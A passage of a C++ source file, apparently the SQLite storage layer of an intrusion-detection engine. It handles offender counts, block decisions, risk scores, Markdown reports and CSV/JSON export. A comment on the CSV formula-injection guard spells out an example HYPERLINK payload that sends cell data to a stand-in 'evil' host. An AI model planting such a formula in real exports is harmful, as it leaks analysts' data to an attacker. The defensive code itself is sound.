                    const auto* t = sqlite3_column_text(raw, c);
                    row[name] = t ? reinterpret_cast<const char*>(t) : "";
                }
            }
        }
        rows.push_back(std::move(row));
    }
    if (rc != SQLITE_DONE) throw std::runtime_error(std::string("query failed: ") + sqlite3_errmsg(db_.get()));
    return rows;
}

void Storage::write_counters(uint64_t ts, const std::vector<std::pair<std::string, uint64_t>>& counters) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3* db = db_.get();
    sqlite3_stmt* st = nullptr;
    if (sqlite3_exec(db, "BEGIN", nullptr, nullptr, nullptr) != SQLITE_OK) return;
    bool ok = sqlite3_exec(db, "DELETE FROM engine_counters", nullptr, nullptr, nullptr) == SQLITE_OK &&
              sqlite3_prepare_v2(db, "INSERT INTO engine_counters(name, value, ts) VALUES(?, ?, ?)", -1, &st, nullptr) ==
                  SQLITE_OK;
    for (const auto& [name, value] : counters) {
        if (!ok) break;
        sqlite3_reset(st);
        sqlite3_bind_text(st, 1, name.c_str(), -1, SQLITE_TRANSIENT);
        sqlite3_bind_int64(st, 2, static_cast<sqlite3_int64>(value));
        sqlite3_bind_int64(st, 3, static_cast<sqlite3_int64>(ts));
        ok = sqlite3_step(st) == SQLITE_DONE;
    }
    sqlite3_finalize(st);
    if (!ok) xlog::error("STORAGE", std::string("writing counters failed: ") + sqlite3_errmsg(db));
    sqlite3_exec(db, ok ? "COMMIT" : "ROLLBACK", nullptr, nullptr, nullptr);
}

void Storage::mark_offline(uint64_t ts) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    const char* sql =
        "INSERT INTO metrics(ts, dropped, passed, tcp, udp, icmp, other, syn_limit, engine_mode) "
        "SELECT ?, dropped, passed, tcp, udp, icmp, other, syn_limit, 'OFFLINE' FROM "
        "(SELECT * FROM metrics ORDER BY ts DESC, rowid DESC LIMIT 1) "
        "UNION ALL SELECT ?, 0, 0, 0, 0, 0, 0, 0, 'OFFLINE' WHERE NOT EXISTS (SELECT 1 FROM metrics)";
    if (sqlite3_prepare_v2(db_.get(), sql, -1, &st, nullptr) != SQLITE_OK) {
        xlog::error("STORAGE", std::string("offline row failed: ") + sqlite3_errmsg(db_.get()));
        return;
    }
    sqlite3_bind_int64(st, 1, static_cast<sqlite3_int64>(ts));
    sqlite3_bind_int64(st, 2, static_cast<sqlite3_int64>(ts));
    if (sqlite3_step(st) != SQLITE_DONE) {
        xlog::error("STORAGE", std::string("offline row failed: ") + sqlite3_errmsg(db_.get()));
    }
    sqlite3_finalize(st);
}

int Storage::get_offense_count(const std::string& ip) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_reset(get_offense_stmt_.get());
    sqlite3_bind_text(get_offense_stmt_.get(), 1, ip.c_str(), -1, SQLITE_STATIC);
    
    int count = 0;
    if (sqlite3_step(get_offense_stmt_.get()) == SQLITE_ROW) {
        count = sqlite3_column_int(get_offense_stmt_.get(), 0);
        uint64_t last_offense = sqlite3_column_int64(get_offense_stmt_.get(), 1);
        uint64_t now = std::time(nullptr);
        if (now > last_offense && (now - last_offense > static_cast<uint64_t>(retention_.offenders_ms / 1000))) {
            count = 0; // expired
            sqlite3_reset(reset_offense_stmt_.get());
            sqlite3_bind_text(reset_offense_stmt_.get(), 1, ip.c_str(), -1, SQLITE_STATIC);
            sqlite3_step(reset_offense_stmt_.get());
        }
    }
    sqlite3_reset(get_offense_stmt_.get()); // ADR-0009: don't leave this parked either
    return count;
}

void Storage::record_offense(const std::string& ip) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    uint64_t now = std::time(nullptr);
    sqlite3_reset(record_offense_stmt_.get());
    sqlite3_bind_text(record_offense_stmt_.get(), 1, ip.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_int64(record_offense_stmt_.get(), 2, now);
    sqlite3_bind_int64(record_offense_stmt_.get(), 3, now);
    sqlite3_step(record_offense_stmt_.get());
}

static std::string escape_md(const std::string& text) {
    std::string out;
    for (char c : text) {
        if (c == '<' || c == '>' || c == '&' || c == '*' || c == '_' || c == '`' || c == '[' || c == ']') {
            out += '\\';
        }
        out += c;
    }
    return out;
}

void Storage::generate_report(const std::string& path) {
    flush();
    std::lock_guard<std::mutex> lock(db_mutex_);
    std::ofstream out(path);
    if (!out) return;
    
    out << "# Intrusion Engine Report\n\n";
    
    sqlite3_stmt* stmt = nullptr;
    
    // Time range
    if (sqlite3_prepare_v2(db_.get(), "SELECT min(ts), max(ts) FROM alerts", -1, &stmt, nullptr) == SQLITE_OK) {
        if (sqlite3_step(stmt) == SQLITE_ROW) {
            const unsigned char* min_ts = sqlite3_column_text(stmt, 0);
            const unsigned char* max_ts = sqlite3_column_text(stmt, 1);
            out << "**Time Range:** " << (min_ts ? (const char*)min_ts : "N/A") << " to " 
                << (max_ts ? (const char*)max_ts : "N/A") << "\n\n";
        }
        sqlite3_finalize(stmt);
    }
    
    out << "## Alerts by Rule\n";
    if (sqlite3_prepare_v2(db_.get(), "SELECT rule, count(*) FROM alerts GROUP BY rule ORDER BY count(*) DESC", -1, &stmt, nullptr) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            out << "- " << escape_md((const char*)sqlite3_column_text(stmt, 0)) << ": " << sqlite3_column_int(stmt, 1) << "\n";
        }
        sqlite3_finalize(stmt);
    }
    out << "\n";
    
    out << "## Alerts by Severity\n";
    if (sqlite3_prepare_v2(db_.get(), "SELECT severity, count(*) FROM alerts GROUP BY severity ORDER BY count(*) DESC", -1, &stmt, nullptr) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            out << "- " << escape_md((const char*)sqlite3_column_text(stmt, 0)) << ": " << sqlite3_column_int(stmt, 1) << "\n";
        }
        sqlite3_finalize(stmt);
    }
    out << "\n";
    
    out << "## MITRE Techniques\n";
    if (sqlite3_prepare_v2(db_.get(), "SELECT mitre, count(*) FROM alerts WHERE mitre != '' GROUP BY mitre ORDER BY count(*) DESC", -1, &stmt, nullptr) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            out << "- " << escape_md((const char*)sqlite3_column_text(stmt, 0)) << ": " << sqlite3_column_int(stmt, 1) << "\n";
        }
        sqlite3_finalize(stmt);
    }
    out << "\n";
    
    out << "## Actions Taken\n";
    if (sqlite3_prepare_v2(db_.get(), "SELECT action, count(*) FROM actions GROUP BY action ORDER BY count(*) DESC", -1, &stmt, nullptr) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            out << "- " << escape_md((const char*)sqlite3_column_text(stmt, 0)) << ": " << sqlite3_column_int(stmt, 1) << "\n";
        }
        sqlite3_finalize(stmt);
    }
    out << "\n";
    
    out << "## Top Attackers\n";
    out << "| IP | Alerts | Offense Count | Label |\n";
    out << "|---|---|---|---|\n";
    if (sqlite3_prepare_v2(db_.get(),
                           "SELECT a.src_ip, count(*), o.offense_count, a.label FROM alerts a "
                           "LEFT JOIN offenders o ON a.src_ip = o.ip GROUP BY a.src_ip ORDER BY count(*) DESC LIMIT 10",
                           -1, &stmt, nullptr) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const unsigned char* ip = sqlite3_column_text(stmt, 0);
            int count = sqlite3_column_int(stmt, 1);
            int offense = sqlite3_column_type(stmt, 2) != SQLITE_NULL ? sqlite3_column_int(stmt, 2) : 0;
            const unsigned char* label = sqlite3_column_text(stmt, 3);
            
            out << "| " << (ip ? escape_md((const char*)ip) : "") 
                << " | " << count 
                << " | " << offense 
                << " | " << (label ? escape_md((const char*)label) : "") << " |\n";
        }
        sqlite3_finalize(stmt);
    }
    out << "\n";
}

bool Storage::insert_decision(const Decision& d) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_reset(insert_decision_stmt_.get());
    sqlite3_bind_text(insert_decision_stmt_.get(), 1, d.ip.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_text(insert_decision_stmt_.get(), 2, d.action.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_text(insert_decision_stmt_.get(), 3, d.reason.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_text(insert_decision_stmt_.get(), 4, d.rule.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_int64(insert_decision_stmt_.get(), 5, d.expires_at_unix);
    sqlite3_bind_int(insert_decision_stmt_.get(), 6, d.ttl_seconds);
    sqlite3_bind_text(insert_decision_stmt_.get(), 7, d.host.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_int64(insert_decision_stmt_.get(), 8, evtime::now_ms());
    const bool ok = sqlite3_step(insert_decision_stmt_.get()) == SQLITE_DONE;
    if (!ok) xlog::error("STORAGE", std::string("decision insert failed: ") + sqlite3_errmsg(db_.get()));
    sqlite3_reset(insert_decision_stmt_.get());
    return ok;
}

bool Storage::insert_scoped(const ScopedDecision& d) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(),
                           "INSERT INTO scoped_decisions(ts_ms, ip, action, ports, rate, reason, rule, expires_at_unix, "
                           "ttl_seconds, host) VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                           -1, &st, nullptr) != SQLITE_OK) {
        xlog::error("STORAGE", std::string("scoped decision insert failed: ") + sqlite3_errmsg(db_.get()));
        return false;
    }
    sqlite3_bind_int64(st, 1, evtime::now_ms());
    sqlite3_bind_text(st, 2, d.ip.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 3, d.action.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 4, d.ports.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_int(st, 5, d.rate);
    sqlite3_bind_text(st, 6, d.reason.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_text(st, 7, d.rule.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_int64(st, 8, d.expires_at_unix);
    sqlite3_bind_int(st, 9, d.ttl_seconds);
    sqlite3_bind_text(st, 10, d.host.c_str(), -1, SQLITE_TRANSIENT);
    const bool ok = sqlite3_step(st) == SQLITE_DONE;
    if (!ok) xlog::error("STORAGE", std::string("scoped decision insert failed: ") + sqlite3_errmsg(db_.get()));
    sqlite3_finalize(st);
    return ok;
}

std::vector<ScopedDecision> Storage::get_active_scoped() {
    std::lock_guard<std::mutex> lock(db_mutex_);
    std::vector<ScopedDecision> out;
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(),
                           "SELECT ip, action, ports, rate, reason, rule, expires_at_unix, ttl_seconds, host FROM ("
                           "  SELECT *, ROW_NUMBER() OVER (PARTITION BY ip ORDER BY id DESC) AS rn"
                           "  FROM scoped_decisions"
                           ") WHERE rn = 1 AND action IN ('block_ports', 'throttle')"
                           "  AND (expires_at_unix = 0 OR expires_at_unix > ?) ORDER BY ip",
                           -1, &st, nullptr) != SQLITE_OK) {
        return out;  // a database from before v8: none
    }
    sqlite3_bind_int64(st, 1, static_cast<sqlite3_int64>(std::time(nullptr)));
    auto text = [st](int i) {
        const unsigned char* t = sqlite3_column_text(st, i);
        return t ? std::string(reinterpret_cast<const char*>(t)) : std::string();
    };
    while (sqlite3_step(st) == SQLITE_ROW) {
        ScopedDecision d;
        d.ip = text(0);
        d.action = text(1);
        d.ports = text(2);
        d.rate = sqlite3_column_int(st, 3);
        d.reason = text(4);
        d.rule = text(5);
        d.expires_at_unix = sqlite3_column_int64(st, 6);
        d.ttl_seconds = sqlite3_column_int(st, 7);
        d.host = text(8);
        if (d.host.empty()) d.host = "local";
        out.push_back(std::move(d));
    }
    sqlite3_finalize(st);
    return out;
}

std::vector<Decision> Storage::get_active_decisions() {
    std::lock_guard<std::mutex> lock(db_mutex_);
    std::vector<Decision> out;
    sqlite3_reset(get_active_decisions_stmt_.get());
    sqlite3_bind_int64(get_active_decisions_stmt_.get(), 1, static_cast<sqlite3_int64>(std::time(nullptr)));
    while (sqlite3_step(get_active_decisions_stmt_.get()) == SQLITE_ROW) {
        Decision d;
        auto* stmt = get_active_decisions_stmt_.get();
        const unsigned char* ip = sqlite3_column_text(stmt, 0);
        const unsigned char* reason = sqlite3_column_text(stmt, 1);
        const unsigned char* rule = sqlite3_column_text(stmt, 2);
        const unsigned char* host = sqlite3_column_text(stmt, 5);
        d.ip = ip ? (const char*)ip : "";
        d.action = "block";
        d.reason = reason ? (const char*)reason : "";
        d.rule = rule ? (const char*)rule : "";
        d.expires_at_unix = sqlite3_column_int64(stmt, 3);
        d.ttl_seconds = sqlite3_column_int(stmt, 4);
        d.host = host ? (const char*)host : "local";
        out.push_back(std::move(d));
    }
    return out;
}

MetricsSummary Storage::get_metrics_summary() {
    flush();
    MetricsSummary m;
    {
        // Scoped deliberately: get_active_decisions() below takes
        // db_mutex_ itself (it's a public method meant to be called
        // standalone, e.g. from GET /decisions), and std::mutex isn't
        // recursive - holding the lock across that call would deadlock.
        std::lock_guard<std::mutex> lock(db_mutex_);

        // Every sqlite3_reset() below is matched by one right after that
        // same statement's single row is read - see ADR-0009. Without the
        // second reset, a statement is left parked mid-execution
        // (SQLITE_ROW, never drained to SQLITE_DONE), and in WAL mode a
        // connection's implicit read transaction only truly ends once
        // *every* statement that participated in it has been reset or
        // finalized. With three statements run back to back on this one
        // connection each call, that left this function's answer able to
        // stick on a stale snapshot indefinitely - confirmed by reproducing
        // it with nothing more than two processes and a plain SQLite file,
        // no XDP/BPF involved at all.
        sqlite3_reset(get_latest_metrics_stmt_.get());
        if (sqlite3_step(get_latest_metrics_stmt_.get()) == SQLITE_ROW) {
            auto* stmt = get_latest_metrics_stmt_.get();
            m.packets.has_data = true;
            m.packets.ts = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 0));
            m.packets.dropped = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 1));
            m.packets.passed = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 2));
            m.packets.tcp = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 3));
            m.packets.udp = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 4));
            m.packets.icmp = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 5));
            m.packets.other = static_cast<std::uint64_t>(sqlite3_column_int64(stmt, 6));
            m.packets.syn_limit = sqlite3_column_int(stmt, 7);
            const unsigned char* mode_text = sqlite3_column_text(stmt, 8);
            m.packets.engine_mode = mode_text ? reinterpret_cast<const char*>(mode_text) : "";
        }
        sqlite3_reset(get_latest_metrics_stmt_.get());

        sqlite3_reset(count_alerts_stmt_.get());
        if (sqlite3_step(count_alerts_stmt_.get()) == SQLITE_ROW) {
            m.alerts_total = sqlite3_column_int64(count_alerts_stmt_.get(), 0);
        }
        sqlite3_reset(count_alerts_stmt_.get());

        {
            sqlite3_stmt* st = nullptr;
            if (sqlite3_prepare_v2(db_.get(), "SELECT list, COUNT(*) FROM list_entries GROUP BY list ORDER BY list", -1, &st,
                                   nullptr) == SQLITE_OK) {
                while (sqlite3_step(st) == SQLITE_ROW) {
                    const unsigned char* name = sqlite3_column_text(st, 0);
                    m.list_ranges.push_back({name ? reinterpret_cast<const char*>(name) : "", sqlite3_column_int64(st, 1)});
                }
            }
            sqlite3_finalize(st);
        }
        sqlite3_reset(get_counters_stmt_.get());
        while (sqlite3_step(get_counters_stmt_.get()) == SQLITE_ROW) {
            auto* st = get_counters_stmt_.get();
            const unsigned char* name = sqlite3_column_text(st, 0);
            m.engine_counters.push_back({name ? reinterpret_cast<const char*>(name) : "",
                                         static_cast<std::uint64_t>(sqlite3_column_int64(st, 1))});
            m.engine_counters_ts = std::max<std::uint64_t>(m.engine_counters_ts, static_cast<std::uint64_t>(sqlite3_column_int64(st, 2)));
        }
        sqlite3_reset(get_counters_stmt_.get());

        sqlite3_reset(count_events_stmt_.get());
        if (sqlite3_step(count_events_stmt_.get()) == SQLITE_ROW) {
            m.events_total = sqlite3_column_int64(count_events_stmt_.get(), 0);
        }
        sqlite3_reset(count_events_stmt_.get());
    }

    m.active_decisions = static_cast<long long>(get_active_decisions().size());
    return m;
}

namespace {
std::string csv_escape(const std::string& field) {
    std::string value = field;

    // Guard against CSV/formula injection (CWE-1236). Several export columns
    // carry attacker-controlled strings - most notably events.user, which is
    // the SSH username an attacker *attempted* to log in with (see
    // SshDetector::handle_line in log_detectors.h), accepted verbatim as long as
    // it's non-whitespace. A crafted value like `=HYPERLINK("http://evil/?"
    // &A1,"x")` would be evaluated as a formula if an analyst opens this
    // CSV in Excel/LibreOffice/Sheets, which is exactly the forensics
    // workflow GET /export exists to support. Prefixing with a single quote
    // is the standard mitigation: spreadsheet applications then render the
    // cell as literal text instead of evaluating it.
    if (!value.empty()) {
        char c0 = value.front();
        if (c0 == '=' || c0 == '+' || c0 == '-' || c0 == '@' || c0 == '\t' || c0 == '\r') {
            value = "'" + value;
        }
    }

    if (value.find_first_of(",\"\n\r") == std::string::npos) return value;
    std::string escaped = "\"";
    for (char c : value) {
        if (c == '"') escaped += '"';
        escaped += c;
    }
    escaped += '"';
    return escaped;
}
} // namespace

// Serializes whatever columns `sql` selects into CSV or JSON, generically —
// this is what lets export_alerts/export_events share one code path despite
// having different schemas.
std::string Storage::run_export(const std::string& sql, const std::vector<int64_t>& binds, const std::string& format,
                                ExportPage* page) {
    ExportPage seen;
    flush();
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* raw_stmt = nullptr;
    if (sqlite3_prepare_v2(db_.get(), sql.c_str(), -1, &raw_stmt, nullptr) != SQLITE_OK) {
        throw std::runtime_error("export query failed to prepare: " + std::string(sqlite3_errmsg(db_.get())));
    }
    StmtPtr stmt(raw_stmt);
    for (size_t i = 0; i < binds.size(); ++i) {
        sqlite3_bind_int64(stmt.get(), static_cast<int>(i + 1), binds[i]);
    }

    const int cols = sqlite3_column_count(stmt.get());
    const bool as_json = (format == "json");

    if (as_json) {
        nlohmann::json arr = nlohmann::json::array();
        while (sqlite3_step(stmt.get()) == SQLITE_ROW) {
            seen.rows++;
            seen.last_id = sqlite3_column_int64(stmt.get(), 0);
            nlohmann::json row;
            for (int i = 0; i < cols; ++i) {
                const char* name = sqlite3_column_name(stmt.get(), i);
                switch (sqlite3_column_type(stmt.get(), i)) {
                    case SQLITE_INTEGER: row[name] = sqlite3_column_int64(stmt.get(), i); break;
                    case SQLITE_FLOAT:   row[name] = sqlite3_column_double(stmt.get(), i); break;
                    case SQLITE_NULL:    row[name] = nullptr; break;
                    default: {
                        const unsigned char* t = sqlite3_column_text(stmt.get(), i);
                        row[name] = t ? std::string((const char*)t) : std::string();
                    }
                }
            }
            arr.push_back(std::move(row));
        }
        if (page) *page = seen;
        return arr.dump();
    }

    std::ostringstream out;
    for (int i = 0; i < cols; ++i) {
        if (i) out << ',';
        out << csv_escape(sqlite3_column_name(stmt.get(), i));
    }
    out << "\r\n";
    while (sqlite3_step(stmt.get()) == SQLITE_ROW) {
        seen.rows++;
        seen.last_id = sqlite3_column_int64(stmt.get(), 0);
        for (int i = 0; i < cols; ++i) {
            if (i) out << ',';
            if (sqlite3_column_type(stmt.get(), i) != SQLITE_NULL) {
                const unsigned char* t = sqlite3_column_text(stmt.get(), i);
                out << csv_escape(t ? (const char*)t : "");
            }
        }
        out << "\r\n";
    }
    if (page) *page = seen;
    return out.str();
}

std::string Storage::export_alerts(const std::string& format, const std::string& since_iso, const std::string& until_iso,
                                  int64_t after_id, int64_t limit, ExportPage* page) {
    std::string sql = "SELECT id, ts, host, rule, src_ip, severity, mitre, action, block_seconds, label FROM alerts WHERE 1=1";
    std::vector<int64_t> binds;
    if (!since_iso.empty()) { sql += " AND ts_ms >= ?"; binds.push_back(parse_bound_ms(since_iso, false)); }
    if (!until_iso.empty()) { sql += " AND ts_ms <= ?"; binds.push_back(parse_bound_ms(until_iso, true)); }
    if (after_id > 0) { sql += " AND id > ?"; binds.push_back(after_id); }
    sql += " ORDER BY id ASC";
    if (limit > 0) { sql += " LIMIT ?"; binds.push_back(limit); }
    return run_export(sql, binds, format, page);
}

std::string Storage::export_events(const std::string& format, const std::string& since_iso, const std::string& until_iso,
                                  int64_t after_id, int64_t limit, ExportPage* page) {
    std::string sql = "SELECT id, ts, host, source, type, src_ip, user, severity, detail FROM events WHERE 1=1";
    std::vector<int64_t> binds;
    if (!since_iso.empty()) { sql += " AND ts_ms >= ?"; binds.push_back(parse_bound_ms(since_iso, false)); }
    if (!until_iso.empty()) { sql += " AND ts_ms <= ?"; binds.push_back(parse_bound_ms(until_iso, true)); }
    if (after_id > 0) { sql += " AND id > ?"; binds.push_back(after_id); }
    sql += " ORDER BY id ASC";
    if (limit > 0) { sql += " LIMIT ?"; binds.push_back(limit); }
    return run_export(sql, binds, format, page);
}

std::vector<Event> Storage::recent_events(int64_t since_ms, const std::vector<std::string>& types, std::size_t limit) {
    std::vector<Event> out;
    if (types.empty() || limit == 0) return out;
    std::string sql = "SELECT * FROM (SELECT ts, source, type, src_ip, user, severity, ts_ms, detail, score "
                      "FROM events WHERE ts_ms >= ? AND type IN (";
    for (std::size_t i = 0; i < types.size(); i++) sql += i ? ",?" : "?";
    sql += ") ORDER BY ts_ms DESC LIMIT ?) ORDER BY ts_ms";
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(), sql.c_str(), -1, &st, nullptr) != SQLITE_OK) return out;
    int i = 1;
    sqlite3_bind_int64(st, i++, since_ms);
    for (const auto& t : types) sqlite3_bind_text(st, i++, t.c_str(), -1, SQLITE_TRANSIENT);
    sqlite3_bind_int64(st, i, static_cast<int64_t>(limit));
    auto text = [st](int c) {
        const unsigned char* v = sqlite3_column_text(st, c);
        return v ? std::string(reinterpret_cast<const char*>(v)) : std::string();
    };
    while (sqlite3_step(st) == SQLITE_ROW) {
        Event e;
        e.ts_iso = text(0);
        e.source = text(1);
        e.type = text(2);
        e.src_ip = text(3);
        e.user = text(4);
        e.severity = sqlite3_column_int(st, 5);
        e.event_time_ms = sqlite3_column_int64(st, 6);
        e.detail = text(7);
        e.score = sqlite3_column_type(st, 8) == SQLITE_NULL ? 1 : sqlite3_column_int(st, 8);
        out.push_back(std::move(e));
    }
    sqlite3_finalize(st);
    return out;
}

std::vector<RiskRow> Storage::load_risk(int64_t since_ms, std::size_t limit) {
    std::vector<RiskRow> out;
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(),
                           "SELECT ip, score, updated_ms, ssh_ms, web_ms, dns_ms, net_ms, cross_ms, alerts, last_rule, "
                           "mail_ms, app_ms, db_ms FROM risk WHERE updated_ms >= ? ORDER BY score DESC LIMIT ?",
                           -1, &st, nullptr) != SQLITE_OK) {
        return out;
    }
    sqlite3_bind_int64(st, 1, since_ms);
    sqlite3_bind_int64(st, 2, static_cast<int64_t>(limit));
    while (sqlite3_step(st) == SQLITE_ROW) {
        RiskRow r;
        const unsigned char* ip = sqlite3_column_text(st, 0);
        r.ip = ip ? reinterpret_cast<const char*>(ip) : "";
        r.score = sqlite3_column_double(st, 1);
        r.updated_ms = sqlite3_column_int64(st, 2);
        r.ssh_ms = sqlite3_column_int64(st, 3);
        r.web_ms = sqlite3_column_int64(st, 4);
        r.dns_ms = sqlite3_column_int64(st, 5);
        r.net_ms = sqlite3_column_int64(st, 6);
        r.cross_ms = sqlite3_column_int64(st, 7);
        r.alerts = sqlite3_column_int(st, 8);
        const unsigned char* rule = sqlite3_column_text(st, 9);
        r.last_rule = rule ? reinterpret_cast<const char*>(rule) : "";
        r.mail_ms = sqlite3_column_int64(st, 10);
        r.app_ms = sqlite3_column_int64(st, 11);
        r.db_ms = sqlite3_column_int64(st, 12);
        out.push_back(std::move(r));
    }
    sqlite3_finalize(st);
    return out;
}

void Storage::save_risk(const RiskRow& r) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(),
                           "INSERT OR REPLACE INTO risk(ip, score, updated_ms, ssh_ms, web_ms, dns_ms, net_ms, cross_ms, "
                           "alerts, last_rule, mail_ms, app_ms, db_ms) VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                           -1, &st, nullptr) != SQLITE_OK) {
        return;
    }
    sqlite3_bind_text(st, 1, r.ip.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_double(st, 2, r.score);
    sqlite3_bind_int64(st, 3, r.updated_ms);
    sqlite3_bind_int64(st, 4, r.ssh_ms);
    sqlite3_bind_int64(st, 5, r.web_ms);
    sqlite3_bind_int64(st, 6, r.dns_ms);
    sqlite3_bind_int64(st, 7, r.net_ms);
    sqlite3_bind_int64(st, 8, r.cross_ms);
    sqlite3_bind_int(st, 9, r.alerts);
    sqlite3_bind_text(st, 10, r.last_rule.c_str(), -1, SQLITE_STATIC);
    sqlite3_bind_int64(st, 11, r.mail_ms);
    sqlite3_bind_int64(st, 12, r.app_ms);
    sqlite3_bind_int64(st, 13, r.db_ms);
    sqlite3_step(st);
    sqlite3_finalize(st);
}

bool Storage::replace_list_entries(const std::map<std::string, std::vector<std::string>>& lists) {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3* db = db_.get();
    if (sqlite3_exec(db, "BEGIN IMMEDIATE", nullptr, nullptr, nullptr) != SQLITE_OK) return false;
    bool ok = sqlite3_exec(db, "DELETE FROM list_entries", nullptr, nullptr, nullptr) == SQLITE_OK;
    sqlite3_stmt* st = nullptr;
    if (ok && sqlite3_prepare_v2(db, "INSERT OR IGNORE INTO list_entries(list, range) VALUES(?, ?)", -1, &st,
                                 nullptr) == SQLITE_OK) {
        for (const auto& [name, ranges] : lists) {
            for (const auto& r : ranges) {
                sqlite3_bind_text(st, 1, name.c_str(), -1, SQLITE_STATIC);
                sqlite3_bind_text(st, 2, r.c_str(), -1, SQLITE_STATIC);
                if (sqlite3_step(st) != SQLITE_DONE) ok = false;
                sqlite3_reset(st);
            }
        }
        sqlite3_finalize(st);
    } else {
        ok = false;
    }
    ok = ok && sqlite3_exec(db, "UPDATE list_state SET version = version + 1 WHERE id = 1", nullptr, nullptr,
                            nullptr) == SQLITE_OK;
    sqlite3_exec(db, ok ? "COMMIT" : "ROLLBACK", nullptr, nullptr, nullptr);
    return ok;
}

int64_t Storage::lists_version() {
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    int64_t v = 0;
    if (sqlite3_prepare_v2(db_.get(), "SELECT version FROM list_state WHERE id = 1", -1, &st, nullptr) == SQLITE_OK) {
        if (sqlite3_step(st) == SQLITE_ROW) v = sqlite3_column_int64(st, 0);
        sqlite3_finalize(st);
    }
    return v;
}

std::map<std::string, std::vector<std::string>> Storage::list_entries() {
    std::map<std::string, std::vector<std::string>> out;
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(), "SELECT list, range FROM list_entries ORDER BY list, range", -1, &st,
                           nullptr) != SQLITE_OK) {
        return out;
    }
    while (sqlite3_step(st) == SQLITE_ROW) {
        const unsigned char* l = sqlite3_column_text(st, 0);
        const unsigned char* r = sqlite3_column_text(st, 1);
        if (l && r) out[reinterpret_cast<const char*>(l)].push_back(reinterpret_cast<const char*>(r));
    }
    sqlite3_finalize(st);
    return out;
}

std::map<std::string, int> Storage::alert_counts(int64_t since_ms) {
    flush();
    std::map<std::string, int> out;
    std::lock_guard<std::mutex> lock(db_mutex_);
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db_.get(), "SELECT rule, COUNT(*) FROM alerts WHERE ts_ms >= ? GROUP BY rule", -1, &st,
                           nullptr) != SQLITE_OK) {
        return out;
    }
    sqlite3_bind_int64(st, 1, since_ms);
    while (sqlite3_step(st) == SQLITE_ROW) {
        const unsigned char* rule = sqlite3_column_text(st, 0);
        if (rule) out[reinterpret_cast<const char*>(rule)] = sqlite3_column_int(st, 1);
    }
    sqlite3_finalize(st);
    return out;
}
